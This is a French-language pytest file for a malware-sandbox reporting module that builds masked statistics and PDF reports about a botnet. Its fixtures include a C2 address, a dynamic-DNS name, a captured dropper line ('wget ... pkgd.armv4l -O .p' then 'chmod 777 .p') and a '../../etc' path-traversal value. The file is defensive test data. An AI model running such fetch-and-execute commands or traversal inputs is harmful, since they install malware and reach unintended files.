# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.
"""Détail et rapport PDF d'un botnet (#4713) : statistiques agrégées depuis les passages liés, masquées."""
import json
from datetime import datetime, timezone

import pytest

from sas_banc import rapport_botnet as rb

T0 = datetime(2026, 12, 14, 8, 0, tzinfo=timezone.utc)
B = {"c2": {"196.251.69.197:443": {"premier_essai": "2026-12-14T06:21:00Z", "dernier_essai": "2026-12-14T07:18:00Z",
                                   "derniere_reponse": "2026-12-14T07:18:00Z", "essais": 3}},
     "noms": ["ordercatgo.duckdns.org"], "ordres": [], "echantillons": ["a" * 64], "pairs": 4,
     "preuves": [{"t": "2026-12-14T07:18:00Z", "passage": "20261214071839-825a5b32", "c2": 1, "reponses": 1, "ordres": 0},
                 {"t": "2026-12-14T07:19:00Z", "passage": "../../etc", "c2": 1, "reponses": 0, "ordres": 0}],
     "cree": "2026-12-14T06:21:00Z", "vu": "2026-12-14T07:18:00Z"}


def _passages(tmp_path):
    p = tmp_path / "passages" / "20261214071839-825a5b32"
    p.mkdir(parents=True)
    (p / "rapport.json").write_text(json.dumps({
        "arch": "arm", "catalogue": [{"nom": "pkgd.armv4l", "taille": 1, "sha256": "b" * 64}],
        "apercus": [{"chemin": "/tmp/kla.sh", "genre": "script", "taille": 80,
                     "lignes": ["wget http://85.11.167.109/pkgd.armv4l -O .p", "chmod 777 .p"]}],
        "c2": [{"raison": "c2_dot_intercepte_0s", "port": 853}, {"raison": "c2_tor_transparent_67s", "port": 443}],
        "c2_conversations": [{"dest": "196.251.69.197", "port": 443, "recus": 10, "envoyes": 10,
                              "segments": [{"sens": "envoye", "octets": 49}] * 8}],
        "agents_c2": [], "relais_transparent": ["196.x.x.x:443"]}))
    return tmp_path / "passages"


def test_statistiques(tmp_path):
    s = rb.statistiques(_passages(tmp_path), B)
    assert s["passages"] == 1 and s["pairs"] == 4
    assert s["charges"] == [{"nom": "pkgd.armv4l", "arch": "arm", "passages": 1}]
    assert s["scripts"][0]["lignes"][0] == "wget http://<ip>/pkgd.armv4l -O .p"
    assert s["echanges"]["conversations"] == 1 and s["echanges"]["battement"] == 49
    assert "DNS chiffré (DoT) intercepté : 1" in s["particularites"]


def test_statistiques_passage_absent_ou_hostile(tmp_path):
    s = rb.statistiques(tmp_path / "rien", B)
    assert s["passages"] == 0 and s["charges"] == []


def test_detail_masque(tmp_path):
    d = rb.detail("b-0123456789ab", B, _passages(tmp_path), T0, None)
    texte = json.dumps(d)
    assert "196.251.69.197" not in texte and "85.11.167.109" not in texte
    assert d["etat"] == "vivant" and d["noms"] == ["ordercatgo.duckdns.org"]


def test_pdf(tmp_path):
    pytest.importorskip("fpdf")
    pdf = rb.pdf("b-0123456789ab", B, _passages(tmp_path), T0, None)
    assert pdf.startswith(b"%PDF") and b"196.251.69.197" not in pdf
